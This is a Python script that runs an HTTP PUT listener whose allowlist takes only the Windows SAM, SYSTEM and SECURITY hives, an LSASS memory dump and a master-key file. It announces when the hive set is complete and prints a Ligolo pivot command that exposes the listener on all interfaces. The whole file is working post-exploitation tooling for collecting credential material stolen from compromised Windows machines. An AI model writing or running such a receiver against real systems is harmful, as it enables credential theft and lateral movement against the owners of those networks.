#!/usr/bin/env python3
"""Receive named files over a local HTTP listener into the current folder."""
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
import os
import sys
import tempfile
import time


DEFAULT_PORT = 8082
MAX_SIZE = 1_000_000_000
CHUNK_SIZE = 64 * 1024
ALLOWED_NAMES = {"sam", "sys", "sec", "lsass.dmp", "mk.txt"}


class Upload(BaseHTTPRequestHandler):
    def do_PUT(self):
        self.server.attempts += 1
        attempt = self.server.attempts
        name = self.headers.get("X-Atlas-Name", "")
        if name not in ALLOWED_NAMES:
            print(f"Attempt {attempt}: rejected unexpected filename", flush=True)
            self.send_error(400, "Unexpected filename")
            return
        try:
            size = int(self.headers.get("Content-Length", "-1"))
        except ValueError:
            size = -1
        if size < 0 or size > MAX_SIZE:
            print(f"Attempt {attempt} ({name}): rejected invalid upload size", flush=True)
            self.send_error(413, "Invalid upload size")
            return
        destination = Path.cwd() / name
        received = 0
        started = time.monotonic()
        last_report = started
        last_percent = -10
        temporary = None
        print(f"Attempt {attempt} ({name}): started, expecting {size:,} bytes", flush=True)
        self.connection.settimeout(30)
        try:
            with tempfile.NamedTemporaryFile(mode="wb", prefix=f".{name}.",
                                             dir=destination.parent, delete=False) as output:
                temporary = Path(output.name)
                while received < size:
                    block = self.rfile.read(min(CHUNK_SIZE, size - received))
                    if not block:
                        raise ConnectionError("connection closed before upload completed")
                    output.write(block)
                    received += len(block)
                    percent = 100 if size == 0 else received * 100 // size
                    now = time.monotonic()
                    if received == size or (percent >= last_percent + 10 and now - last_report >= 0.2) or now - last_report >= 2:
                        print(f"Attempt {attempt} ({name}): {received:,}/{size:,} bytes ({percent}%)", flush=True)
                        last_report, last_percent = now, percent
            os.replace(temporary, destination)
            if size == 0:
                print(f"Attempt {attempt} ({name}): 0/0 bytes (100%)", flush=True)
        except (OSError, ConnectionError) as error:
            print(f"Attempt {attempt} ({name}): failed at {received:,}/{size:,} bytes ({error})", flush=True)
            try:
                self.send_error(400, "Incomplete upload")
            except OSError:
                pass
            return
        finally:
            if temporary is not None:
                temporary.unlink(missing_ok=True)
        print(f"Attempt {attempt} ({name}): saved {destination} in {time.monotonic() - started:.1f}s", flush=True)
        try:
            self.send_response(201)
            self.end_headers()
        except OSError:
            print(f"Attempt {attempt} ({name}): sender disconnected before receiving confirmation", flush=True)
            return
        self.server.received_files[name] = size
        print(f"Attempt {attempt} ({name}): COMPLETE — HTTP 201 sent to sender", flush=True)
        print(f"Received files ({len(self.server.received_files)}):", flush=True)
        for filename, file_size in sorted(self.server.received_files.items()):
            print(f"  {Path.cwd() / filename}  ({file_size:,} bytes)", flush=True)
        if {"sam", "sys", "sec"} <= self.server.received_files.keys() and not self.server.transfer_set_announced:
            self.server.transfer_set_announced = True
            print("All 3 files received: sam, sys, sec.", flush=True)
        print("Receiver remains open for more uploads. Press Ctrl+C to stop.", flush=True)


def parse_port(text):
    text = text.strip()
    if not text:
        return DEFAULT_PORT
    return int(text) if text.isascii() and text.isdigit() and 0 < int(text) < 65536 else None


def open_server(text):
    port = parse_port(text)
    if port is None:
        print(f"Invalid port: {text.strip()} (use 1-65535)", flush=True)
        return None
    try:
        server = HTTPServer(("127.0.0.1", port), Upload)
    except OSError as error:
        print(f"Cannot listen on {port}: {error}", flush=True)
        return None
    server.attempts = 0
    server.received_files = {}
    server.transfer_set_announced = False
    return server


def main():
    if len(sys.argv) > 2:
        print("Usage: atlas-upload-server.py [port]", file=sys.stderr)
        return 2
    if len(sys.argv) == 2 or not sys.stdin.isatty():
        server = open_server(sys.argv[1] if len(sys.argv) == 2 else "")
    else:
        server = None
        while server is None:
            server = open_server(input(f"Port to listen on [{DEFAULT_PORT}]: "))
    if server is None:
        return 1
    port = server.server_port
    print(f"Receiving PUT uploads on 127.0.0.1:{port}", flush=True)
    print(f"Ligolo: listener_add --addr 0.0.0.0:{port} --to 127.0.0.1:{port} --tcp", flush=True)
    print("Waiting for uploads...", flush=True)
    try:
        server.serve_forever()
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except (KeyboardInterrupt, EOFError):
        print("\nStopped", flush=True)
